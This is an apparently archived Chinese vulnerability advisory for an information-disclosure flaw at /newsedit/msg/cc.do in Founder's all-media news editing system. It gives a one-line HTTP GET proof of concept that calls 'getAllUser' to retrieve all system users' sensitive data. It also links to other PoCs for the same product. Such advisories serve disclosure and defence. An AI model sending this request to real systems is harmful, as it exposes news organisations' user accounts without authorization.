---
title: 方正畅享全媒体采编系统 /newsedit/msg/cc.do 信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄露
vendor: 方正
product: 方正畅享全媒体采编系统
published: '2026-07-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/-Zf5TL8gVXoNv6TNXq19PYO3428eFg_vu228pn3yU2OL7inhHYfqiU-u_yyCobgyqvGBkDQ86hcL2D5jpH6eoi6D6j8lQQT0eFRuEETAQ5ONKBbS9vF89tWslFoFKOXXXRcu
references:
- https://github.com/adminlove520/pocWiki/blob/main/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9Fbinary.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2828119.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FimageProxy.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8syn.do%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3548048.html
---

# 方正畅享全媒体采编系统 /newsedit/msg/cc.do 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-Zf5TL8gVXoNv6TNXq19PYO3428eFg_vu228pn3yU2OL7inhHYfqiU-u_yyCobgyqvGBkDQ86hcL2D5jpH6eoi6D6j8lQQT0eFRuEETAQ5ONKBbS9vF89tWslFoFKOXXXRcu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄露
- **影响产品**：方正畅享全媒体采编系统
- **收录日期**：2026-07-24
- **PoC 状态**：Public

## 描述

方正畅享全媒体采编系统是北京北大方正电子有限公司面向新闻媒体行业推出的内容生产与管理平台。该系统覆盖选题策划、采访写稿、编辑加工、审核签发、多渠道发布等全流程业务，支持报纸、网站、客户端、新媒体等多终端协同采编，广泛应用于报社、融媒体中心等新闻出版单位。方正畅享全媒体采编系统 /newsedit/msg/cc.do 接口存在信息泄露漏洞，攻击者可获取系统用户敏感信息。

## PoC

```http
GET /newsedit/msg/cc.do?invoke=getAllUser&UserCode=sysAdmin HTTP/1.1
```

独立文件：[`pocs/2026/2026_方正畅享全媒体采编系统-newsedit-msg-cc-do-信息泄露漏洞.http`](../../pocs/2026/2026_方正畅享全媒体采编系统-newsedit-msg-cc-do-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/adminlove520/pocWiki/blob/main/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9Fbinary.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2828119.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FimageProxy.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8syn.do%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3548048.html
